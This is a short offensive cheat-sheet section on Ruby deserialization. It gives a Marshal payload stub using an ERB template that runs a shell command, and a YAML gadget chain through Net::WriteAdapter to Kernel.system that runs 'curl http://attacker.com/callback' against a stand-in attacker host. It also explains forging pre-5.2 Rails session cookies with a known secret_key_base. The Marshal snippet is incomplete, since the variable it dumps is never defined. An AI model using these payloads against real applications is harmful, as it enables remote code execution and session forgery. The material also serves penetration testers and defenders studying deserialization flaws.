# Ruby Deserialization

`Marshal.load` and `YAML.load` both instantiate arbitrary objects and are common
sinks in Rails applications.

### Marshal.load Gadgets

```ruby
# Gem::Requirement chain (Ruby 2.x) / Gem::Installer (varies by version)
# ERB template execution chain
require 'erb'
class Exploit
  def initialize
    @template = "<%= `id` %>"
  end
end
payload = Marshal.dump(exploit_chain)
encoded = Base64.strict_encode64(payload)
```

### YAML.load Gadgets

```yaml
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
       read: 0
       header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
       socket: &1 !ruby/object:Gem::RequestSet
           sets: !ruby/object:Net::WriteAdapter
               socket: !ruby/module 'Kernel'
               method_id: :system
           git_set: "curl http://attacker.com/callback"
       method_id: :resolve
```

Rails session cookies before 5.2 used signed but not encrypted Marshal data. With
the `secret_key_base`, you forge session cookies containing gadget chains.

---
